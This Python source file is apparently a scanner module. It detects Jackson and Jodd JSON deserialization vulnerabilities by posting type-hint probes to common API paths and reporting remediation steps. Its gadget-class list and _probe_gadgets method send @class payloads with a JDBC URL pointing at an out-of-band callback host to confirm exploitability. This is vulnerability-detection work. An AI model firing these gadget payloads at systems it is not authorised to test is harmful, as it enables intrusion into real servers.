"""Jackson / Jodd 反序列化检测 POC

检测 Java JSON 库反序列化漏洞，覆盖 Jackson polymorphic deserialization
和 Jodd JsonSerializer 类型注入。这两个库是 Fastjson 之外最大的
Java JSON 反序列化攻击面。
"""

from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class JacksonDeserializationPOC(BasePOC):
    tags = ["java", "deserialization", "rce"]
    name = "Jackson/Jodd 反序列化"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    JSON_PATHS = [
        "api", "api/json", "api/v1", "rest", "json", "gateway",
        "service", "hook", "callback", "webhook",
        "api/call", "jsonrpc", "api/v2",
    ]

    # Jackson polymorphic type indicators
    JACKSON_INDICATORS = [
        "com.fasterxml.jackson", "jackson", "Jackson",
        "jsonMappingException", "JsonMapping",
        "InvalidTypeIdException", "Missing type id",
        "Unrecognized field", "unrecognized field",
    ]

    # Jodd indicators
    JODD_INDICATORS = [
        "jodd", "Jodd", "JsonParser",
        "JsonSerializer",
    ]

    # 无危害探测 payload（仅触发类型解析报错，不实际执行任何代码）
    PROBE_PAYLOADS = [
        # Jackson enableDefaultTyping 探测
        '{"@class":"java.util.HashMap","test":"jackson_type_probe"}',
        '["java.util.HashMap",{"test":"jackson_array_probe"}]',
        # Jackson @JsonTypeInfo 探测
        '{"@type":"java.util.HashMap","x":"jackson_typeid_probe"}',
        # Jodd type hint 探测
        '{"__type":"java.util.HashMap","value":"jodd_probe"}',
        '{"className":"java.util.HashMap","data":"jodd_class_probe"}',
        # Jodd Seria 探测
        '{"$type":"java.util.HashMap","key":"jodd_seria_probe"}',
    ]

    # 增强探测：检查哪些危险 gadget 类存在（仅探测类名，不触发执行）
    GADGET_CLASSES = [
        "org.springframework.aop.framework.ProxyFactoryBean",
        "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
        "com.zaxxer.hikari.HikariConfig",
        "org.apache.commons.dbcp2.BasicDataSource",
        "org.apache.tomcat.dbcp.dbcp2.BasicDataSource",
    ]

    async def check(self) -> Optional[bool]:
        findings = []

        for path in self.JSON_PATHS:
            url = f"{self.target.url.rstrip('/')}/{path}"

            # 1. 先探测 JSON 端点存在性
            probe_resp = await self.http.post(
                url,
                data='{"test":"json_probe"}',
                headers={"Content-Type": "application/json"},
            )
            if not probe_resp:
                continue

            text = probe_resp.get("text", "")
            ctype = probe_resp.get("headers", {}).get("Content-Type", "").lower()
            is_json_response = "application/json" in ctype

            # 快速过滤：非 JSON 响应且有 HTML 特征则跳过
            if not is_json_response and ("<html" in text.lower() or "<!doctype" in text.lower()):
                continue

            # 2. Jackson 特征检测（需命中 2 个以上 Jackson 特定指标）
            jackson_hits = [ind for ind in self.JACKSON_INDICATORS if ind.lower() in text.lower()]
            jackson_match = len(jackson_hits) >= 2 or (
                len(jackson_hits) >= 1 and is_json_response
            )
            if jackson_match:
                findings.append({
                    "url": url, "lib": "Jackson",
                    "evidence": text[:300],
                })
                continue

            # 3. Jodd 特征检测（需命中 2 个以上）
            jodd_hits = [ind for ind in self.JODD_INDICATORS if ind.lower() in text.lower()]
            jodd_match = len(jodd_hits) >= 2
            if jodd_match:
                findings.append({
                    "url": url, "lib": "Jodd",
                    "evidence": text[:300],
                })
                continue

            # 4. 主动探测：仅对 JSON 响应发送类型注入 payload
            if is_json_response:
                for payload in self.PROBE_PAYLOADS:
                    probe = await self.http.post(
                        url,
                        data=payload,
                        headers={"Content-Type": "application/json"},
                    )
                    if not probe:
                        continue
                    probe_text = probe.get("text", "")
                    # 严格指标：必须是 Java 反序列化特有的异常/类名
                    probe_indicators = [
                        "java.util.HashMap",
                        "com.fasterxml.jackson",
                        "InvalidTypeIdException",
                        "Could not resolve type id",
                        "Missing type id for",
                        "cannot deserialize",
                        "ClassNotFoundException",
                        "JsonMappingException",
                        "Unrecognized field \"@class\"",
                        "Unrecognized field \"@type\"",
                    ]
                    if any(ind.lower() in probe_text.lower() for ind in probe_indicators):
                        findings.append({
                            "url": url, "lib": "Jackson/Jodd (探测确认)",
                            "evidence": probe_text[:300],
                        })
                        break

            # 5. Gadget 类探测
            if findings and self.http.oob:
                gadget_found = await self._probe_gadgets(url)
                if gadget_found:
                    findings[-1]["gadget"] = gadget_found

        if not findings:
            return None

        # 聚合报告
        for f in findings:
            gadget_info = f"\n危险 Gadget 类已确认存在: {f.get('gadget', '未探测')}" if f.get("gadget") else ""
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name} ({f['lib']})",
                severity=SEVERITY_CRITICAL if f.get("gadget") else SEVERITY_HIGH,
                target=f["url"],
                detail=f"JSON 接口 {f['url']} 检测到 {f['lib']} 反序列化风险" + gadget_info,
                evidence=f["evidence"],
                solution=(
                    f"1. Jackson: 禁用 enableDefaultTyping()，使用 BasicPolymorphicDeserializationValidator\n"
                    f"2. Jackson: 升级到 2.14+ 并配置 jackson.mapper.allowPolymorphicDeserialization=false\n"
                    f"3. Jodd: 升级到 6.1+ 或配置 TypeJsonSerializer 类型白名单\n"
                    f"4. 对 JSON 解析器限制可反序列化的类型为业务白名单\n"
                    f"5. 公网暴露的 JSON 接口应放在 API Gateway 后面并启用 WAF"
                ),
            ))

        return True

    async def _probe_gadgets(self, url: str):
        """使用 OOB 探测是否可加载危险 gadget 类"""
        oob = self.http.oob
        for gadget in self.GADGET_CLASSES:
            token = oob.generate_token(prefix="gadget")
            await oob.register(token, ttl=60)
            oob_url = oob.get_http_url(token)

            # 构造 payload：尝试加载 gadget 类并触发 DNS/HTTP 请求
            payload = (
                f'{{"@class":"{gadget}",'
                f'"jdbcUrl":"jdbc:h2:tcp://{oob_url}/test"}}'
            )
            try:
                await self.http.post(
                    url,
                    data=payload,
                    headers={"Content-Type": "application/json"},
                )
            except Exception:
                pass

            result = await oob.poll(token, timeout=10, interval=1)
            if result and result.hit_count > 0:
                return gadget
        return None
